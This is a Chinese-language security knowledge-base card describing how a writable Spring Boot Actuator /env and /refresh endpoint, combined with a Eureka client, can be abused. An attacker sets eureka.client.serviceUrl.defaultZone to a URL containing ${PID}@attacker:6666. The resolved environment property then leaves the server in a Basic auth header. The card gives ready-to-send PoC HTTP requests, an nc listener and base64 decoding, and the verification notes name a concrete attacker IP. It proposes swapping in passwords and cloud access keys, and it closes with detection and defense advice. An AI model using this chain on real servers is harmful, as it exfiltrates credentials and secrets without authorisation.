---
id: web-java-framework-spring-actuator-env-eureka-placeholder-property-exfil
title: Spring Boot Actuator env + refresh：eureka.client.serviceUrl.defaultZone 中的 ${属性} 占位符被解析后，经 Eureka 出站请求的 Basic 认证头外带环境属性（PID 示例）
type: scenario
domain: web
path: web/java/framework/spring
technique: actuator-env-eureka-placeholder-property-exfiltration
tags:
- java
- spring
- spring-boot
- spring-cloud
- actuator
- env
- refresh
- eureka
- placeholder
- basic-auth
- exfiltration
- info-disclosure
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-22'
updated: '2026-12-09'
verification:
  verified_by: verifier-V1011
  verified_at: '2026-12-09T21:55:12+08:00'
  notes: '已对照原文核对：图片18-23逐张核对——18 /env 显示 PID 43281；19 POST /env 写入 eureka.client.serviceUrl.defaultZone=http://${PID}@49.233.81.159:6666/ 且响应原样回显属性；20 /env 页面仍显示未解析占位符；21 nc -lvp 6666 监听；22 POST /refresh 返回 200 [];；23 Eureka 请求头 User-Agent: Java-EurekaClient/v1.4.11、Authorization: Basic NjE1NDk6bnVsbA==，base64 解码为 61549:null。图02 确认 spring-boot-starter-parent 1.4.7.RELEASE + spring-cloud Camden；图05 /health 确认 Spring Cloud Eureka Discovery Client。卡片已正确注明 /env 显示 PID 43281 与出站解出 61549 不同（不同启动实例/时间点截图）；原文仅以 PID 演示，password 等敏感键外带为合理推断且卡内已标注未实测。原文未给受影响版本区间（仅演示环境），不设 affected_versions。skipped 的五个场景（Jolokia XXE、reloadByURL JNDI、createJNDIRealm、bootstrap.location YAML、eureka XStream）对应 verified 卡均已确认存在。dedup 最高候选 eureka XStream 卡(cos 0.925)为同触发面不同 sink/效果（本卡占位符解析+Basic头外带 vs 恶意XML反序列化RCE），非同链，独立成卡成立；dup-scan.json 无涉本卡 pair。卡内无 sources/source_url/作者/文章ID，path 合法。未执行 PoC。'
url: /docs/web/java/framework/spring/web-java-framework-spring-actuator-env-eureka-placeholder-property-exfil/
draft: false
kb_aliases:
- Actuator env ${PID} 外带
- eureka serviceUrl 占位符外带
- Basic 认证头泄露环境属性
- Spring 配置属性外带
- eureka.client.serviceUrl.defaultZone
---

## 一句话结论

当 Spring Boot Actuator 的 `/env` 可写、`/refresh` 可达且应用集成 Eureka 客户端时，把 `eureka.client.serviceUrl.defaultZone` 设为 `http://${某环境属性}@攻击者:端口/` 并触发刷新：Spring 在消费该属性时会把 `${...}` 占位符解析成真实的环境属性值（原文以 `PID` 为例），Eureka 客户端访问该地址时会把 URL 中的 userinfo 作为 HTTP Basic 认证发送，攻击者监听端口抓包并 base64 解码 `Authorization` 头即可得到属性值；该通道不依赖恶意响应，可用于读取 `/env` 中被脱敏或不便直接展示的配置项。

## 原理

- **env 可写是前提**：引入 Spring Cloud 库后，Actuator 的 `/env`（1.x）或 `/actuator/env`（2.x）默认允许修改 Spring Environment 属性，标有 `@ConfigurationProperties` 的 Bean 可以被重新绑定；`/refresh` 触发配置刷新，让相关组件重新读取属性值。
- **属性值中的占位符会被解析**：Spring 的 Environment 在属性被消费时会解析 `${name}` / `${name:default}` 占位符，用当前环境中的同名属性替换。把 `eureka.client.serviceUrl.defaultZone` 写成 `http://${PID}@attacker:6666/` 后，Eureka 客户端读取到的是解析后的 `http://<真实PID>@attacker:6666/`。
- **URL userinfo 变成 Basic 认证**：Eureka 客户端按注册中心 URL 发起 HTTP 请求；URL 中的 `user:pass@host` 会被 HTTP 客户端转换为 `Authorization: Basic base64(user:pass)` 头。原文设置 `http://${PID}@attacker:6666`，Eureka 实际发出 `Authorization: Basic NjE1NDk6bnVsbA==`，解码为 `61549:null`，即把解析后的 PID 放在用户名位置、密码为空。
- **为什么值得用这条通道**：Actuator `/env` 对敏感键通常显示 `******`，直接读不到真实值；而占位符解析发生在服务端组件消费属性时，解析后的真实值随出站请求离开目标，可绕过展示层脱敏。凡是能被 Environment 解析、且能安全放进 URL userinfo/path 的属性（系统属性、环境变量、application 配置等）都可尝试外带。**注意**：原文只以未脱敏的 `PID` 演示了“解析后外带”这一机制；把 `${password}` 等被 `/env` 脱敏的敏感键外带属于同一机制的合理推断，原文未实测。
- **原文演示**：先访问 `/env` 确认应用含 Spring Cloud Eureka Discovery Client（`/health` 可见 `eureka` 组件），演示环境 Spring Boot 1.4.7 / spring-cloud Camden、eureka-client 1.4.11；随后 `POST /env` 写入带 `${PID}` 的 defaultZone、`POST /refresh` 触发，攻击机 `nc -lvp 6666` 收到 Eureka 请求并解码出 PID。文中 `/env` 页面显示的 PID 与出站请求解出的 PID 数值不同，应为不同启动实例/时间点的截图，不影响占位符外带机制。

## 触发条件

- Actuator `env` 端点对外暴露且可写（1.x `/env`、2.x `/actuator/env`），`refresh` 端点可达。
- 应用集成 Spring Cloud Netflix Eureka 客户端，`eureka.client.serviceUrl.defaultZone` 可被 env 修改，且客户端在 refresh 后会按新地址请求注册中心。
- 目标可出站访问攻击者地址；攻击者能监听端口并读取请求头。
- 待外带属性在 Environment 中可解析，且其值能放进 URL 的 userinfo 或路径（含特殊字符时需考虑 URL 编码限制）。

## 利用步骤

1. 访问 `/env`（或 `/actuator/env`）确认端点可读写，并确认应用为 Eureka 客户端（`/health` 中可见 `eureka`/`discoveryComposite`）。
2. 向 env 写入带占位符的注册中心地址（1.x 表单；2.x 为 JSON `{"name":"eureka.client.serviceUrl.defaultZone","value":"..."}`）：
   `eureka.client.serviceUrl.defaultZone=http://${PID}@attacker:6666/`
3. 请求 `/refresh`（或 `/actuator/refresh`），触发 Eureka 客户端重建并读取新地址。
4. 在攻击机监听端口，抓取 Eureka 客户端请求，取 `Authorization: Basic <base64>`。
5. `echo <base64> | base64 -d` 得到 `属性值:null`，即泄露目标环境属性；需要其他属性时把 `${PID}` 换成对应属性名重复以上步骤。
6. 测试完成后恢复原 `defaultZone` 值，避免影响业务注册。

## PoC

```http
POST /env HTTP/1.1
Host: target:8090
Content-Type: application/x-www-form-urlencoded
Content-Length: 72

eureka.client.serviceUrl.defaultZone=http://${PID}@attacker:6666/
```

```http
POST /refresh HTTP/1.1
Host: target:8090
```

```bash
# 攻击机监听，等待 Eureka 客户端请求
nc -lvp 6666
# 收到（原文示例）：
#   User-Agent: Java-EurekaClient/v1.4.11
#   Authorization: Basic NjE1NDk6bnVsbA==
echo NjE1NDk6bnVsbA== | base64 -d
# 61549:null   ← 解析后的 PID 位于 Basic 认证用户名
```

## 变体与关联

- **同通道不同利用**：[[web-java-framework-spring-actuator-eureka-client-xstream-deserialization-rce]] 同样使用“env 改 eureka defaultZone + refresh”让 Eureka 客户端请求攻击者服务器，但攻击者返回 XStream gadget XML 触发反序列化 RCE；本卡不需要恶意响应，利用的是属性占位符解析后的出站外带（信息泄露），两者 sink 与效果不同。
- **可替换属性**：除 `PID` 外，任何 Environment 可解析的属性（如数据源口令、云厂商 AK/SK、内部地址）都可作为占位符尝试外带，只要值能放入 URL userinfo/path；特殊字符可能被 URL 编码或截断，需要按 HTTP 客户端行为调整。
- **同类出站通道**：其他能通过 `/env` 改写、且由 refresh 触发向攻击者地址发起请求的组件（注册中心、配置中心、指标上报等）都可构造类似的“属性解析 → 出站外带”链。
- **与直接读 env 的关系**：`/env` 明文可读时无需本技巧；当敏感值被 `******` 脱敏或只关心运行时真实值时，该通道更有价值。

## 检测与防御

- **检测（请求）**：`/env` 写入 `eureka.client.serviceUrl.defaultZone`，且值包含 `${...}` 占位符或外部 IP/域名；紧随其后的 `/refresh` 请求；Eureka 客户端对陌生注册中心的出站连接与失败重试。
- **检测（流量/日志）**：目标侧 Eureka 请求的 `Authorization: Basic` 内容不符合正常账号格式（如值:null）；应用日志中出现向外部地址注册/拉取配置的异常。
- **防御**：Actuator 端点最小化暴露并加认证（关闭 env/refresh 或设为只读，`management.endpoints.web.exposure.include` 不含 env/refresh）；不要把可写配置与 Eureka 客户端等出站组件组合暴露；限制应用出站访问白名单；对敏感环境变量使用不可解析的密钥管理方式；及时轮换可能被外带的凭据。
